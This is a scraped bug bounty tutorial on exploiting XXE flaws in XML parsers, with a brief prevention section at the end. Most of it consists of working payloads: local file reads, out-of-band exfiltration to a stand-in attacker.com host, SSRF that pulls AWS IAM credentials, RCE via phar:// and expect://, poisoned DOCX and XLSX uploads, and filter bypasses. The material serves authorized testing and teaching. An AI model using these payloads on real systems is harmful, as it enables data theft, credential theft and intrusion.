# YesWeHack - The ultimate Bug Bounty guide to exploiting XXE (Pwnii, 2026-02-06)
Source: https://www.yeswehack.com/learn-bug-bounty/xml-external-entity-guide-xxe
Scraped: 2026-11-29

## Where XML parsers hide (hidden attack surface)
- Document processing (DOCX/XLSX/PPTX = ZIP archives of XML): resume screeners, invoice/XLSX processors, PPTX converters.
- API endpoints with content negotiation: Spring Boot/Express may invoke an XML parser when Content-Type switches application/json -> application/xml even if XML "unsupported".
- Legacy SOAP services (inherently XML).
- SVG image processors (SVG is XML): avatar/logo upload.
Key: you don't need to see `<xml>` in docs. Parsers: Java DOM/SAX, Python lxml/xml.etree, PHP libxml.

## Why vulnerable
Modern parsers disable external entities by default. XXE comes from: legacy code/outdated libs (entities on by default), explicit enabling (`setFeature("http://xml.org/sax/features/external-general-entities", true)`), custom configs overriding secure defaults, third-party libs that internally enable entities.

## Impact
Arbitrary file read (/etc/passwd, C:\boot.ini, source, config, creds) -> SSRF to internal infra / cloud metadata -> RCE in specific configs (PHP expect://) -> DoS (Billion Laughs). High/critical in bug bounty, especially with demonstrated impact (AWS creds, internal admin).

## Classic XXE scenario (product import API)
POST /api/products/import, Content-Type: application/xml. Inject:
```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE products [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<products><product><name>&xxe;</name><price>999</price><category>Test</category></product></products>
```
Response reflects the file contents in `name`. Requires app to reflect parsed XML.

## Blind XXE OOB (document conversion service)
Host evil.dtd at http://attacker.com/evil.dtd:
```
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/log?data=%file;'>">
%eval;
%exfil;
```
Initial payload:
```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd"> %xxe; ]>
<document><title>Quarterly Report</title><content>Test content</content></document>
```
Server log receives GET /log?data=prod-docs-01. Prevalent in backend processors, document converters, async import.

## Error-based XXE (egress filtered)
Trigger parse error whose message embeds the read file. Parser throws `File not found: /nonexistent/root:x:0:0:...`.

### Error-based with local DTD (works with blocked egress)
Common local DTDs: /usr/share/xml/fontconfig/fonts.dtd, /usr/share/yelp/dtd/docbookx.dtd. GoSecure dtd-finder lists paths + has a tool.
fonts.dtd has entity `%constant`; redefine it:
```
<?xml version="1.0"?>
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">
<!ENTITY % constant 'aaa)>
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
<!ELEMENT aa (bb'>
%local_dtd;
]>
<message>anything</message>
```
Error: `XML parsing error: file:///nonexistent/root:x:0:0:root:/root:/bin/bash (No such file or directory)`.

### Error-based with remote DTD
Initial: `<!DOCTYPE root [ <!ENTITY % ext SYSTEM "http://attacker.com/evil.dtd"> %ext; ]><root></root>`
evil.dtd:
```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

## File upload XXE
XML-based: DOCX/XLSX/PPTX (ZIP of XML), SVG. Server extracts/parses for thumbnail, metadata, indexing, conversion. XLSX especially (automated invoice/HR processors).
- XXElixir automates XLSX injection: `python3 XXElixir.py --file template.xlsx --url https://attacker.com/xxe --output poisoned.xlsx`. Injects into xl/workbook.xml.
- Canarytokens MS Excel test: if NO alert but file processed -> likely a command-line parser (Apache POI/openpyxl/EPPlus) with fewer restrictions -> good XXE candidate.
- DOCX: unzip, edit word/document.xml adding DOCTYPE + entity, put `&xxe;` inside `<w:t>`, `zip -r ../malicious.docx *`, upload. Preview displays file contents.

## Content-Type manipulation
Switch Content-Type json -> application/xml or text/xml on JSON endpoints; frameworks with content negotiation auto-parse XML. Convert body to XML with a root element.

## XXE -> SSRF (AWS metadata)
```
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]>
<request><data>&xxe;</data></request>
```
Then fetch /latest/meta-data/iam/security-credentials/<role> -> AccessKeyId/SecretAccessKey/Token. Server-originated (trusted), reaches internal + metadata even behind firewall.

## XXE -> RCE
- Java deserialization: ysoserial payload.ser uploaded, then `<!ENTITY xxe SYSTEM "file:///app/uploads/.../payload.ser">` - reading the serialized object triggers deserialization. (Note: this is the YesWeHack framing; deserialization RCE on file read is parser/config-dependent.)
- PHP phar://: upload malicious phar with `__destruct` running system(), `<!ENTITY xxe SYSTEM "phar:///var/www/uploads/exploit.phar">`.
- PHP expect:// wrapper (if expect ext enabled): `<!ENTITY xxe SYSTEM "expect://id">`.

## Bypasses
- UTF-16 encoding: `iconv -f UTF-8 -t UTF-16BE` - ASCII filters miss it, parser still processes. See mohemiv "Evil XML" for WAF bypass encodings.
- HTML entity encoding inside the path: `file://&#x2F;etc&#x2F;passwd` bypasses literal "/etc/passwd" filters.
- Parameter-entity indirection when direct ENTITY blocked: `<!ENTITY % dtd SYSTEM "http://attacker.com/bypass.dtd"> %dtd;` - external DTD holds the real entities.
- Uncommon content types: image/svg+xml, SOAP text/xml.
- XInclude when DOCTYPE stripped/rejected: `<data xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></data>`. `parse="text"` reads non-XML files as plaintext. Also `href="http://internal.company.com/admin"` for SSRF. No DOCTYPE needed -> bypasses DOCTYPE filters.

## Prevention
Disable external entities at parser level.
- Java: `dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`; disable external-general-entities + external-parameter-entities; `setXIncludeAware(false)`; `setExpandEntityReferences(false)`.
- Python: use defusedxml.
- PHP: `libxml_disable_entity_loader(true)` (historical) / avoid LIBXML_NOENT.
Allowlist input; prefer JSON; defense in depth (network segmentation, least-priv IAM, safe error handling).
